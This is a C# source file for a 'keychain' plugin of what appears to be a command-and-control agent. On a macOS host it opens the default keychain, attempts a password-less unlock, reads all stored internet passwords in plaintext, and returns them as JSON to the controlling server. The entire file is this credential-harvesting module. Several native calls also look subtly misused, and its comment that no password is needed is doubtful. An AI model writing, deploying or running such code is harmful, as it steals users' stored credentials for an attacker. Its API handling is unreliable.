using Agent.Interfaces;
using Agent.Models;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json.Serialization;

namespace Agent
{
    internal sealed class KeychainItemOutput
    {
        [JsonPropertyName("password")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Password { get; set; }

        [JsonPropertyName("error")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Error { get; set; }
    }

    internal sealed class KeychainOutput
    {
        [JsonPropertyName("items")]
        public List<KeychainItemOutput> Items { get; set; } = new();
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(KeychainOutput))]
    [JsonSerializable(typeof(KeychainItemOutput))]
    internal partial class KeychainOutputJsonContext : JsonSerializerContext
    {
    }

    public class Plugin : IPlugin
    {
        public string Name => "keychain";
        private IMessageManager messageManager { get; set; }

        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
        }

        public async Task Execute(ServerJob job)
        {
            IntPtr keychain = IntPtr.Zero;
            try
            {
                if (Native.SecKeychainCopyDefault(ref keychain) != Native.errSecSuccess)
                {
                    messageManager.WriteError(job.task.id, "Failed to get the default keychain.", "keychain_default_failed");
                    return;
                }

                if (!UnlockKeychain(keychain))
                {
                    messageManager.WriteError(job.task.id, "Failed to unlock the keychain.", "keychain_unlock_failed");
                    return;
                }

                if (!TryFetchKeychainItems(keychain, out List<KeychainItemOutput> items, out string fetchError))
                {
                    messageManager.WriteError(job.task.id, fetchError, "keychain_search_failed");
                    return;
                }

                messageManager.WriteJson(
                    job.task.id,
                    new KeychainOutput { Items = items },
                    KeychainOutputJsonContext.Default.KeychainOutput);
            }
            catch (Exception ex)
            {
                messageManager.WriteError(job.task.id, ex.Message, "keychain_error");
            }
            finally
            {
                if (keychain != IntPtr.Zero)
                {
                    Native.SecKeychainItemFreeContent(keychain);
                }
            }
        }

        private static bool UnlockKeychain(IntPtr keychain)
        {
            const int passwordLength = 0; // Keychain password is not required for unlocking
            int result = Native.SecKeychainUnlock(keychain, (uint)passwordLength, null, Native.kSecUnlockStateStatus);
            return result == Native.errSecSuccess;
        }

        private static bool TryFetchKeychainItems(IntPtr keychain, out List<KeychainItemOutput> items, out string error)
        {
            items = new List<KeychainItemOutput>();
            error = string.Empty;
            IntPtr searchRef = IntPtr.Zero;

            try
            {
                if (Native.SecKeychainSearchCreateFromAttributes(keychain, Native.kSecClassInternetPassword, IntPtr.Zero, ref searchRef) != Native.errSecSuccess)
                {
                    error = "Failed to create keychain search.";
                    return false;
                }

                IntPtr itemRef = IntPtr.Zero;
                while (Native.SecKeychainSearchCopyNext(searchRef, ref itemRef) == Native.errSecSuccess)
                {
                    try
                    {
                        items.Add(ReadKeychainItem(itemRef));
                    }
                    finally
                    {
                        if (itemRef != IntPtr.Zero)
                        {
                            Native.SecKeychainItemFreeContent(itemRef);
                            itemRef = IntPtr.Zero;
                        }
                    }
                }

                return true;
            }
            finally
            {
                if (searchRef != IntPtr.Zero)
                {
                    Native.SecKeychainItemFreeContent(searchRef);
                }
            }
        }

        private static KeychainItemOutput ReadKeychainItem(IntPtr itemRef)
        {
            int length = 0;
            IntPtr data = IntPtr.Zero;
            try
            {
                if (Native.SecKeychainItemCopyContent(itemRef, ref length, ref data) == Native.errSecSuccess)
                {
                    byte[] passwordBytes = new byte[length];
                    Marshal.Copy(data, passwordBytes, 0, length);
                    return new KeychainItemOutput
                    {
                        Password = Encoding.UTF8.GetString(passwordBytes),
                    };
                }

                return new KeychainItemOutput
                {
                    Error = "Failed to copy keychain item content.",
                };
            }
            finally
            {
                if (data != IntPtr.Zero)
                {
                    Native.SecKeychainItemFreeContent(data);
                }
            }
        }
    }
}
